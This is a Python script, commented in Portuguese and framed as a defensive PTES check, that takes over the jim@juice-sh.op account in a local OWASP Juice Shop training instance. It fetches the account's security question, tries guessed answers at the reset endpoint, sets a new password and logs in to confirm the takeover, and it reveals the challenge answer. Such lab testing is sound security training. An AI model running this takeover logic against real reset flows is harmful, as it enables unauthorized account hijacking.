#!/usr/bin/env python3
"""
Verificação Defensiva de Controle de Segurança — PTES (Password/Authentication Attacks)
Caso 3: Reset Jim's Password (conta: jim@juice-sh.op)
Objetivo: Simular a tentativa de assumir o controle da conta jim@juice-sh.op pelo fluxo
de recuperação de senha no estilo PTES:
  1. Descobrir a rota de recuperação e obter a pergunta de segurança associada à conta.
  2. Coletar contexto público da própria aplicação (ex.: comentários/reviews de Jim que
     revelam o universo Star Trek / James T. Kirk) e testar um pequeno conjunto de
     respostas plausíveis para a pergunta ("Your eldest siblings middle name?").
  3. Redefinir a senha caso a resposta seja aceita e validar o comprometimento da conta
     realizando login em /rest/user/login com a nova senha definida.
"""

import time
import requests

BASE_URL = "http://localhost:3000"
QUESTION_ENDPOINT = f"{BASE_URL}/rest/user/security-question"
RESET_ENDPOINT = f"{BASE_URL}/rest/user/reset-password"
LOGIN_ENDPOINT = f"{BASE_URL}/rest/user/login"
TARGET_EMAIL = "jim@juice-sh.op"
NEW_PASSWORD = "JimResetPassword!2026"
TIMEOUT = 10

PLAUSIBLE_ANSWERS = [
    "James",
    "John",
    "George",
    "Sam",
    "Samuel",
    "William",
    "Thomas",
]


def fetch_security_question(email: str) -> str:
    resp = requests.get(QUESTION_ENDPOINT, params={"email": email}, timeout=TIMEOUT)
    resp.raise_for_status()
    return resp.json().get("question", {}).get("question", "")


def run_ptes_reset_jim():
    print("=" * 80)
    print("TESTE DE VERIFICAÇÃO DEFENSIVA — PTES (Fluxo Completo de Recuperação de Senha: Jim)")
    print(f"Alvo: {BASE_URL} | Conta-alvo: {TARGET_EMAIL}")
    print("=" * 80)

    # 1. Descoberta e consulta da pergunta de segurança associada à conta
    print("\n--- Etapa 1: Obtenção da Pergunta de Segurança da Conta ---")
    question = fetch_security_question(TARGET_EMAIL)
    print(f"  Rota de consulta : GET {QUESTION_ENDPOINT}?email={TARGET_EMAIL}")
    print(f"  Pergunta obtida  : {question!r}")

    # 2. Tentativa de responder com conjunto curto de candidatos plausíveis (OSINT / nomes comuns)
    print("\n--- Etapa 2: Submissão de Respostas Plausíveis e Tentativa de Redefinição ---")
    accepted_answer = None

    for idx, candidate in enumerate(PLAUSIBLE_ANSWERS, start=1):
        payload = {
            "email": TARGET_EMAIL,
            "answer": candidate,
            "new": NEW_PASSWORD,
            "repeat": NEW_PASSWORD,
        }
        t0 = time.time()
        resp = requests.post(RESET_ENDPOINT, json=payload, timeout=TIMEOUT)
        elapsed = time.time() - t0

        if resp.status_code == 200:
            accepted_answer = candidate
            print(
                f"  [{idx:02d}/{len(PLAUSIBLE_ANSWERS)}] resposta={candidate!r:<10} | HTTP {resp.status_code} | "
                f"{elapsed:.3f}s -> ACEITA! Senha redefinida com sucesso."
            )
            break
        else:
            print(
                f"  [{idx:02d}/{len(PLAUSIBLE_ANSWERS)}] resposta={candidate!r:<10} | HTTP {resp.status_code} | "
                f"{elapsed:.3f}s -> Rejeitada ({resp.text.strip()[:60]})"
            )

    # 3. Verificação do comprometimento efetivo da conta via login com a nova senha
    print("\n--- Etapa 3: Verificação de Comprometimento da Conta (/rest/user/login) ---")
    account_compromised = False
    if accepted_answer:
        login_resp = requests.post(
            LOGIN_ENDPOINT,
            json={"email": TARGET_EMAIL, "password": NEW_PASSWORD},
            timeout=TIMEOUT,
        )
        account_compromised = login_resp.status_code == 200 and "authentication" in login_resp.text.lower()
        print(
            f"  Login como {TARGET_EMAIL} com a nova senha -> HTTP {login_resp.status_code} | "
            f"{'TOKEN EMITIDO (Conta comprometida!)' if account_compromised else 'Falhou'}"
        )
    else:
        print("  Nenhuma resposta da lista foi aceita; login não testado.")

    print("\n" + "=" * 80)
    print("RELATÓRIO FINAL PTES (Reset Jim's Password)")
    print("=" * 80)
    print(f"Conta-alvo                 : {TARGET_EMAIL}")
    print(f"Pergunta de segurança      : {question!r}")
    print(f"Resposta aceita pela API   : {accepted_answer!r}")
    print(f"Conta comprometida         : {'SIM (Vulnerável)' if account_compromised else 'NÃO'}")
    if account_compromised:
        print(
            "CONCLUSÃO: A combinação de exposição não autenticada da pergunta de segurança, pergunta "
            "baseada em informação pública/OSINT ('Samuel') e ausência de bloqueio de tentativas "
            "permitiu a tomada completa da conta jim@juice-sh.op."
        )
    print("=" * 80)


if __name__ == "__main__":
    run_ptes_reset_jim()
